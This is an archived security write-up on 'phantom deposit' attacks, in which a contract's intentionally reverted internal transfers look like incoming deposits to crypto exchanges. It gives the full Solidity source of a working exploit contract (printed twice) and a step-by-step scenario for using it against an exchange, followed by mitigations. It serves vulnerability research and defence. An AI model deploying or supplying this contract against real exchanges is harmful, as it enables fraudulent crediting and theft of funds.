# The Art of the Phantom Deposit

- **Source URL:** https://medium.com/@silviosaturnowk/the-art-of-the-phantom-deposit-a-study-on-vulnerabilities-in-crypto-exchanges-3a356153bfe2?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20241001161333/https://medium.com/@silviosaturnowk/the-art-of-the-phantom-deposit-a-study-on-vulnerabilities-in-crypto-exchanges-3a356153bfe2
- **Fetched:** 2026-12-24
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7397 (id 7397)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# **The Art of the Phantom Deposit: a study on vulnerabilities in crypto exchanges**

This report analyzes a critical vulnerability in cryptocurrency exchanges arising from the mishandling of internal transaction failures within the blockchain. By reverse-engineering a smart contract used in a known attack, I demonstrate how an attacker can create the illusion of Ether (ETH) deposits without transferring any actual funds. The exploit leverages low-level function calls and intentional transaction reverts to generate failed internal transactions that appear as incoming transfers to an exchange’s deposit address. I replicate the attack by developing a smart contract that mimics the original exploit, highlighting the technical mechanisms involved and the risks posed to exchanges that do not rigorously verify deposit transactions.

**Introduction**

Cryptocurrency exchanges are pivotal in the digital asset ecosystem, enabling the trading and management of various cryptocurrencies. The security of these platforms is paramount, yet they remain targets for sophisticated attacks that exploit subtle vulnerabilities in blockchain protocols and smart contract behaviors. One such vulnerability involves the manipulation of internal transactions within the Ethereum network to create false deposit transactions.

In this report, I explore **how an attacker can deceive an exchange into crediting their account without transferring any actual Ether**. This is achieved by crafting a smart contract that attempts an Ether transfer to the exchange’s deposit address but intentionally reverts the transaction internally. The main transaction remains successful on the blockchain, and the failed internal transaction appears in the exchange’s transaction history. If the exchange relies solely on the appearance of incoming transactions without verifying the success of fund transfers, it may incorrectly credit the attacker’s account.

I delve into the technical aspects of this exploit by reverse-engineering the smart contract used in an original attack \[1\]\[2\] and developing a similar contract to replicate the exploit. My analysis includes the mechanisms by which the attack operates, the potential impact on exchanges, and recommendations for mitigating such vulnerabilities.

The vulnerability has a widespread and significant impact. The entities at risk include, but are not limited to, related centralized exchanges, centralized wallets, Ethereum token smart contracts, and more. Based on statistics, thousands smart contracts are vulnerable, among which are some well-known tokens and exchanges. This is not merely a potential vulnerability — it’s an active, real-world attack!

**Ethereum Transactions and Internal Calls**

Ethereum allows for complex interactions through smart contracts, which can execute operations and interact with other contracts or addresses. Transactions on Ethereum can result in **internal transactions** — calls made from one contract to another during the execution of a transaction. These internal transactions are part of the transaction’s execution trace and are not standalone transactions recorded on the blockchain ledger in the same way external transactions are.

A crucial aspect of Ethereum’s behavior is its handling of transaction failures. When a contract function **reverts** during execution, all state changes made during that function are undone. However, the main transaction can still be recorded as successful if the revert is properly handled within the contract’s logic. External observers may see traces of attempted internal transactions, including those that ultimately failed, within the transaction’s execution trace.

**Exchange Deposit Mechanisms**

Cryptocurrency exchanges typically provide users with unique deposit addresses to send funds. The exchange monitors these addresses for incoming transactions to credit the user’s account accordingly. The security of this mechanism hinges on accurately detecting and validating genuine deposits. If an exchange’s deposit system only checks for the presence of an incoming transaction to a deposit address — without verifying the transaction’s success or the actual transfer of funds — it becomes vulnerable to exploitation through manipulated internal transactions.

# **Analysis of the Attack**

**Reverse Engineering the Original Contract**

The original attack was conducted using a smart contract deployed at address 0xe06A1966ADde5A37D9Dad97AA9D8cf669F970185 on the Polygon network \[2\]. By examining the transaction history and behavior of this contract, I discerned that it utilized low-level calls and intentional reverts to create failed internal transactions appearing as deposits to the exchange’s address. The contract’s mechanism involves attempting an Ether transfer to the target address within a function that ultimately reverts, ensuring that the internal transaction fails. The main transaction, however, does not revert because the contract handles the failure internally, allowing it to complete successfully on the blockchain.

**Replication of the Attack via Smart Contract**

To replicate the attack, I developed a smart contract named FailingInternalTransfer that mirrors the behavior of the original exploit. The contract enables the owner to attempt an Ether transfer to a specified recipient while intentionally causing the internal transaction to fail, ensuring the main transaction remains successful.

**Contract Implementation**

Below is the complete source code of the *FailingInternalTransfer* contract:

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract FailingInternalTransfer {
    address public owner;
    event TransferFailed(address recipient, uint256 amount);
    event Deposit(address sender, uint256 amount);
    event Withdrawal(address recipient, uint256 amount);
    constructor() {
        owner = msg.sender;
    }
    modifier onlyOwner() {
        require(msg.sender == owner, "Only the owner can perform this action");
        _;
    }
    /// @notice Attempts to transfer Ether to a recipient, but the call intentionally fails
    /// @param _recipient The address of the recipient
    /// @param _amount The amount to transfer in Wei
    function attemptEtherTransfer(address payable _recipient, uint256 _amount) public onlyOwner {
        require(_amount > 0, "Amount must be greater than zero");
        require(_amount <= address(this).balance, "Insufficient contract balance");
        // Prepare the function call data
        bytes memory data = abi.encodeWithSignature("internalTransfer(address,uint256)", _recipient, _amount);
        // Use low-level call to call internalTransfer function
        (bool success, ) = address(this).call{value: 0}(data);
        if (!success) {
            // Handle the failure without reverting
            emit TransferFailed(_recipient, _amount);
        }
        // The transaction continues without revert
    }
    /// @notice Internal function that attempts to transfer Ether and then reverts
    /// @param _recipient The address of the recipient
    /// @param _amount The amount to transfer in Wei
    function internalTransfer(address payable _recipient, uint256 _amount) public {
        require(msg.sender == address(this), "Only callable by contract itself");
        // Attempt to send Ether
        (bool success, ) = _recipient.call{value: _amount}("");
        require(success, "Ether transfer failed");
        // Intentionally revert after the transfer
        revert("Intentional revert after transfer");
    }
    /// @notice Deposits Ether into the contract
    function deposit() public payable {
        require(msg.value > 0, "Must send Ether");
        emit Deposit(msg.sender, msg.value);
    }
    /// @notice Allows the owner to withdraw accumulated funds from the contract
    /// @param _amount The amount to withdraw in Wei
    function withdraw(uint256 _amount) public onlyOwner {
        require(_amount <= address(this).balance, "Requested amount exceeds balance");
        // Use call instead of transfer
        (bool success, ) = payable(owner).call{value: _amount}("");
        require(success, "Withdraw failed");
        emit Withdrawal(owner, _amount);
    }
    /// @notice Returns the current balance of the contract
    /// @return The balance in Wei
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
contract FailingInternalTransfer {
    address public owner;
    event TransferFailed(address recipient, uint256 amount);
    event Deposit(address sender, uint256 amount);
    event Withdrawal(address recipient, uint256 amount);
    constructor() {
        owner = msg.sender;
    }
    modifier onlyOwner() {
        require(msg.sender == owner, "Only the owner can perform this action");
        _;
    }
    /// @notice Attempts to transfer Ether to a recipient, but the call intentionally fails
    /// @param _recipient The address of the recipient
    /// @param _amount The amount to transfer in Wei
    function attemptEtherTransfer(address payable _recipient, uint256 _amount) public onlyOwner {
        require(_amount > 0, "Amount must be greater than zero");
        require(_amount <= address(this).balance, "Insufficient contract balance");
        // Prepare the function call data
        bytes memory data = abi.encodeWithSignature("internalTransfer(address,uint256)", _recipient, _amount);
        // Use low-level call to call internalTransfer function
        (bool success, ) = address(this).call{value: 0}(data);
        if (!success) {
            // Handle the failure without reverting
            emit TransferFailed(_recipient, _amount);
        }
        // The transaction continues without revert
    }
    /// @notice Internal function that attempts to transfer Ether and then reverts
    /// @param _recipient The address of the recipient
    /// @param _amount The amount to transfer in Wei
    function internalTransfer(address payable _recipient, uint256 _amount) public {
        require(msg.sender == address(this), "Only callable by contract itself");
        // Attempt to send Ether
        (bool success, ) = _recipient.call{value: _amount}("");
        require(success, "Ether transfer failed");
        // Intentionally revert after the transfer
        revert("Intentional revert after transfer");
    }
    /// @notice Deposits Ether into the contract
    function deposit() public payable {
        require(msg.value > 0, "Must send Ether");
        emit Deposit(msg.sender, msg.value);
    }
    /// @notice Allows the owner to withdraw accumulated funds from the contract
    /// @param _amount The amount to withdraw in Wei
    function withdraw(uint256 _amount) public onlyOwner {
        require(_amount <= address(this).balance, "Requested amount exceeds balance");
        // Use call instead of transfer
        (bool success, ) = payable(owner).call{value: _amount}("");
        require(success, "Withdraw failed");
        emit Withdrawal(owner, _amount);
    }
    /// @notice Returns the current balance of the contract
    /// @return The balance in Wei
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
```
# **Technical Explanation**

**Contract Overview**

The **FailingInternalTransfer** contract is crafted to illustrate how an attacker could exploit certain weaknesses in cryptocurrency exchanges by simulating Ether deposits without actually transferring any funds. The contract allows the owner to initiate an Ether transfer to a recipient; however, this transfer is intentionally designed to fail internally while the main transaction remains successful on the blockchain. This technique can mislead exchanges that do not thoroughly verify the success of internal transactions.

**Attempting Ether Transfer with Intentional Failure**

The **attemptEtherTransfer** function permits the owner to start an Ether transfer to a specified recipient. The function executes the following steps:

1. **Validation Checks**: It first confirms that the transfer amount is positive and that the contract holds enough Ether to cover the transfer amount.
2. **Preparing Low-Level Call Data**: The function encodes the function signature and parameters for the **internalTransfer** function using abi.encodeWithSignature. This encoding prepares the data necessary for a low-level call.
3. **Performing Low-Level Call**: Instead of calling **internalTransfer** directly, the function uses a low-level call (address(this).call(data)) to invoke it. This approach is critical because it allows the contract to capture the success or failure of the internal call without reverting the entire transaction if the internal call fails.
4. **Handling Failure**: If the low-level call returns a failure status (which it will, due to the intentional revert in **internalTransfer**), the function handles this gracefully by emitting a **TransferFailed** event. Importantly, it does not revert the main transaction, allowing it to complete successfully.

**Internal Transfer Function with Intentional Revert**

The **internalTransfer** function is responsible for attempting the Ether transfer and then intentionally causing it to fail. It follows these steps:

1. **Access Restriction**: The function ensures it can only be called by the contract itself by checking that the msg.sender is the contract’s address. This prevents external entities from invoking it directly.
2. **Ether Transfer Attempt**: It attempts to send Ether to the recipient using a low-level call (\_recipient.call{value: \_amount}(“”)), which forwards all available gas. This method is chosen over transfer or send to avoid gas limit issues and to ensure the transfer doesn’t fail due to insufficient gas.
3. **Transfer Success Verification**: After the transfer attempt, the function checks whether the Ether transfer was successful. If the transfer fails, it reverts with an error message.
4. **Intentional Revert**: Regardless of the transfer outcome, the function then intentionally reverts the transaction using revert(). This action undoes any state changes made within the function, including the Ether transfer, effectively canceling the transfer while making it appear as if an attempt was made.

**Use of Low-Level Call Instead of Standard Revert**

In the **attemptEtherTransfer** function, a low-level call is employed to invoke **internalTransfer**. The use of address(this).call(data) is pivotal because:

- **Error Handling**: Low-level calls return a boolean indicating success or failure, rather than reverting the transaction on failure. This allows the contract to detect the failure of **internalTransfer** without causing the entire transaction to revert.
- **Transaction Continuation**: By capturing the failure and handling it (e.g., emitting an event), the main transaction can proceed and be mined successfully, despite the internal failure.
- **Visibility of Attempted Transfer**: The failed internal transaction is recorded in the transaction’s execution trace, which can be viewed on blockchain explorers. This can create the illusion of an attempted transfer to external observers.

This contrasts with a standard function call, where a revert in the called function would bubble up and cause the entire transaction to revert. By using a low-level call, the contract maintains control over the transaction flow and can prevent unwanted reversion of the main transaction.

**Potential Exploit Scenario**

An attacker could utilize this contract in the following manner:

1. **Deployment and Funding**: The attacker deploys the **FailingInternalTransfer** contract and funds it with Ether.
2. **Initiating the False Deposit**: The attacker calls **attemptEtherTransfer**, specifying the exchange’s deposit address as the recipient and the desired amount of Ether to “deposit.”
3. **Execution of Internal Transfer**: The contract prepares and executes a low-level call to **internalTransfer**, which attempts to transfer Ether to the exchange’s address.
4. **Intentional Failure**: Within **internalTransfer**, after the Ether transfer attempt, the function intentionally reverts. This causes the internal transaction to fail, and no Ether is actually transferred to the exchange.
5. **Completion of Main Transaction**: The failure of the internal call is captured in **attemptEtherTransfer**, but the main transaction does not revert. An event (**TransferFailed**) is emitted to log the failed attempt, but on the blockchain, the transaction appears successful.

**Observations**

- **Blockchain Explorer View**: The transaction appears successful on the blockchain. The internal transaction to the exchange’s address is visible and shows an attempted Ether transfer that failed.
- **Exchange Vulnerability**: If an exchange’s deposit system only monitors for incoming transactions to its addresses without verifying whether the Ether was actually transferred, it might mistakenly credit the attacker’s account based on the presence of the internal transaction.

By focusing on the critical functions and the use of the low-level call to control transaction behavior, this explanation highlights how the contract operates to create the illusion of an Ether transfer while preventing the actual transfer of funds. The intentional failure of the internal function, coupled with the success of the main transaction, is central to understanding the potential exploit and emphasizes the need for thorough transaction verification in exchanges.

**Vulnerability in Crypto Exchanges**

The vulnerability arises from exchanges relying on superficial monitoring of incoming transactions without verifying the actual transfer of funds. Internal transactions that fail can still appear in transaction histories and execution traces, potentially misleading deposit monitoring systems. An exchange that credits user accounts based solely on the detection of an incoming transaction to a deposit address is susceptible to this exploit.

The potential impact includes:

- **Financial Loss**: The exchange credits the attacker’s account with Ether that was never received. The attacker can withdraw assets from the exchange, resulting in a net loss.
- **Operational Risk**: The exchange may face operational challenges in identifying and rectifying the fraudulent transactions.
- **Reputational Damage**: Such exploits can undermine user trust and damage the exchange’s credibility.

**Mitigation Strategies**

To safeguard against this vulnerability, exchanges must implement comprehensive deposit verification processes.

**Rigorous Transaction Verification**

- **Transaction Status Checking**: Exchanges should verify that the transaction’s status is successful (status: 1 in the transaction receipt). This involves checking the transaction receipt obtained from an Ethereum node or a reliable service.
- **Balance Confirmation**: Before crediting a user’s account, confirm that the exchange’s wallet balance has actually increased by the deposited amount. This requires querying the wallet’s balance after the transaction is confirmed.
- **Internal Transaction Analysis**: Examine the internal transaction trace to ensure that the Ether was successfully transferred and not reverted. This involves parsing the transaction’s execution trace and verifying that the Ether transfer to the deposit address was successful.

**Security Policies and Procedures**

- **Delayed Credit Mechanisms**: Implement a delay between detecting a deposit and crediting the user’s account. This provides additional time to verify the transaction thoroughly.
- **Whitelisting and Blacklisting**: Accept deposits only from known, trusted sources or contracts. Transactions originating from suspicious contracts can be flagged for manual review.
- **Staff Training and Awareness**: Ensure that personnel are educated on blockchain transaction mechanics and potential exploits. Regular training sessions can help staff recognize unusual patterns or anomalies in transaction data.
- **Incident Response Planning**: Develop and maintain protocols for responding to suspected fraudulent activities promptly and effectively.

# **Conclusion**

The exploitation of internal transaction failures poses a significant risk to cryptocurrency exchanges. By reverse-engineering the original attack and replicating it through a smart contract, I have demonstrated how an attacker can create the illusion of a deposit without transferring any Ether. Exchanges must adopt robust verification mechanisms that extend beyond superficial transaction monitoring to safeguard against such vulnerabilities. Implementing stringent security measures, enhancing monitoring systems, and educating staff are essential steps in protecting the integrity of exchange platforms.

**References**

\[1\] Panda. “CertiK-Kraken: The Battle Between White Hats and Black Hats.” *Medium*, 2022. Available: [https://medium.com/@pandaly520/certik-kraken-the-battle-between-white-hats-and-black-hats-1aaa3408d85d](/@pandaly520/certik-kraken-the-battle-between-white-hats-and-black-hats-1aaa3408d85d)

\[2\] Contract Used in the Original Attack: Ethereum Address 0xe06A1966ADde5A37D9Dad97AA9D8cf669F970185. Available: [https://polygonscan.com/address/0xe06a1966adde5a37d9dad97aa9d8cf669f970185](https://polygonscan.com/address/0xe06a1966adde5a37d9dad97aa9d8cf669f970185)

\[3\] “The Battle Between White Hats and Black Hats.” *WeChat Article*, 2022. Available: [https://mp.weixin.qq.com/s/k8nOSPFpmT0J9\_fEYc0iJQ](https://mp.weixin.qq.com/s/k8nOSPFpmT0J9_fEYc0iJQ)

*Note: The replication of this attack was conducted for research purposes to understand the vulnerability and develop mitigation strategies. It is essential to use this knowledge ethically and responsibly to enhance the security of blockchain platforms.*
